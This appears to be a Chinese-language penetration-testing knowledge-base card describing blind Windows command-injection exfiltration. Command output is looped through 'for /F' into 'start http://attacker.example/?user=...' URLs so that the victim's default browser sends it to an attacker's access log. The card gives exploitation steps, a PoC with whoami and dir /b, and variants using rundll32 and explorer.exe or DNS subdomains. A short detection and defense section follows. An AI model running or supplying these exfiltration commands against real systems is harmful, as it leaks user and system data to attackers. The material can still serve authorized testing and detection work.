---
id: web-generic-command-injection-blind-exfil-start-default-browser-url
title: Windows 无回显命令执行借默认浏览器外带：for /F 逐行把输出拼进 URL，start 经 ShellExecute 打开浏览器请求攻击者访问日志
type: scenario
domain: web
path: web/generic
technique: blind-command-exec-start-default-browser-url-query-exfil
tags:
- command-injection
- blind
- exfiltration
- windows
- browser
- http
- oob
- cmd
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1432
  verified_at: '2026-12-20T17:00:17+08:00'
  notes: 已对照原文核对：for /F %s in ('whoami') do start http://attacker:8080/?user=%s 与 for /F %s in ('dir /b') do start http://... 外带、打开目标浏览器注释均与原文一致；攻击者地址已替换为 attacker.example
url: /docs/web/generic/web-generic-command-injection-blind-exfil-start-default-browser-url/
draft: false
kb_aliases:
- start 打开浏览器外带
- for /F start http 外带
- 默认浏览器 URL 外带
- 无回显命令执行浏览器回显
- ShellExecute URL 外带
- start 浏览器请求日志
---

## 一句话结论

Windows 命令执行无回显、又没有 curl/wget 可用时，可用 `for /F %s in ('whoami') do start http://attacker:8080/?user=%s`：`for /F` 把命令输出的每一行读进 `%s`，`start <URL>` 经 ShellExecute 交给系统默认浏览器打开，浏览器随即向攻击者发出携带该行输出的 HTTP GET，攻击者从自己的访问日志读回；`dir /b` 列目录同理。这条通道只依赖 cmd 内建命令和一个已安装的默认浏览器。

## 原理

- **`for /F` 逐行取值**：`for /F %s in ('whoami') do ...` 执行括号内命令并把标准输出的每一行依次赋给 `%s`（交互式 cmd 写 `%s`，批处理里写 `%%s`）；命令输出不需要回显给请求方，循环内部直接消费。
- **`start <URL>` 走 ShellExecute**：cmd 的 `start` 对 `http://` 这类 URL 并不当文件处理，而是调用 ShellExecute，按系统注册的 URL 协议处理器交给默认浏览器打开；浏览器随后主动发出真实 HTTP GET。
- **数据放在查询串里**：`?user=%s` 把当前行输出拼进 URL 查询串（也可拼进路径），访问日志记录请求行即得到输出；这利用了浏览器进程的网络栈，不要求命令执行点自己回显 stdout，也不要求目标有 curl/wget/powershell。
- **附加效应**：该 URL 会留在目标浏览器历史/会话里（原文提到会打开目标浏览器）；每个输出行各触发一次 `start`，因此多行命令会弹多个标签/窗口、在日志里形成多条请求。
- **限制**：URL 不允许空格等字符，命令输出若含空格、`&`、`%`、中文等可能被浏览器截断或改写，适合 `whoami`、`hostname`、`dir /b` 这类单 token 输出；多个标签页可能引起用户注意；无浏览器的 Server Core/容器环境 `start` 会失败；服务会话能否弹出可见窗口取决于会话，但 ShellExecute 仍会尝试启动默认浏览器。

## 触发条件

- 目标为 Windows，有可执行 `cmd.exe` 复合命令（`for /F`、`start`）的命令执行点，且当前拿不到回显或回显被限制。
- 系统装有浏览器并注册了 HTTP 默认协议处理器（`start http://...` 能拉起浏览器）。
- 目标可出站访问攻击者 HTTP 端口（或任何能看到访问日志的 Web 服务）。
- 每行输出能放进 URL（不含需转义的空白/特殊字符时最稳妥）。

## 利用步骤

1. 攻击者起一个会记录访问日志的 HTTP 服务（如 `python -m http.server 8080`，或 nginx 访问日志/VPS 上的监听）。
2. 通过命令执行点提交：`for /F %s in ('whoami') do start http://attacker:8080/?user=%s`。
3. 在访问日志里看到 `GET /?user=<输出>`，`user=` 后面即命令输出。
4. 列出目录：`for /F %s in ('dir /b') do start http://attacker:81/?user=%s`，按日志顺序恢复目录清单。

## PoC

```bat
:: Windows 交互式 cmd；写成 .bat 批处理时把 %s 改为 %%s
for /F %s in ('whoami') do start http://attacker.example:8080/?user=%s
for /F %s in ('dir /b') do start http://attacker.example:81/?user=%s
```

```text
# 攻击者 python -m http.server 8080 访问日志示例
GET /?user=desktop-01\admin HTTP/1.1
```

说明：仅用于授权测试；`attacker.example` 换成自己的监听主机。输出含空格或 `&`/`#` 等字符时 URL 会被拆断，可改用只输出单 token 的命令，或对 `%s` 做 `&`→`^&` 之类转义处理后再拼。

## 变体与关联

- 变体：同样走浏览器，把输出拼进路径（`/whoami/%s`）或 Host 子域名（需可改 hosts/DNS，`%s.attacker.example` 配泛解析 DNS；注意 `<` `>` 等字符不可作主机名）；启动方式可换 `rundll32 url.dll,FileProtocolHandler http://...` 或 `explorer.exe http://...`，都交给默认浏览器。
- 变体：`start "" "http://..."` 可避免第一个带引号参数被当成窗口标题；对 `dir /b` 这种多行输出，每行一次 `start`。
- 关联：同族盲命令执行 HTTP 外带卡 [[web-generic-command-injection-blind-exfil-wget]]（wget --header/--post-file）、[[web-generic-command-injection-blind-exfil-windows-http-invoke-webrequest]]（certutil hex + Invoke-WebRequest/mshta URL 路径外带）、[[web-generic-command-injection-blind-exfil-netcat]]、[[web-generic-command-injection-blind-exfil-telnet]]；DNS 版见 [[pentest-c2-windows-blind-cmd-dns-hex-echo]]。
- 边界：无默认浏览器、被 AppLocker/WDAC 禁止启动浏览器、出站 HTTP 被代理阻断、输出含 URL 非法字符时失效。

## 检测与防御

- 检测：进程树异常链——Web 服务/脚本宿主 → cmd.exe → 浏览器进程（iexplore/msedge/chrome/firefox），命令行含 `http://...?...` 且带系统信息；浏览器访问日志/代理日志中出现查询串为 `whoami`、`hostname`、`dir /b` 结果的请求；浏览器历史出现指向陌生 IP 的异常 URL。
- 防御：Web 进程最小权限并禁止派生子进程/浏览器；AppLocker/WDAC 限制浏览器由服务账户启动；出站 HTTP 走代理并审计；修复命令注入点。
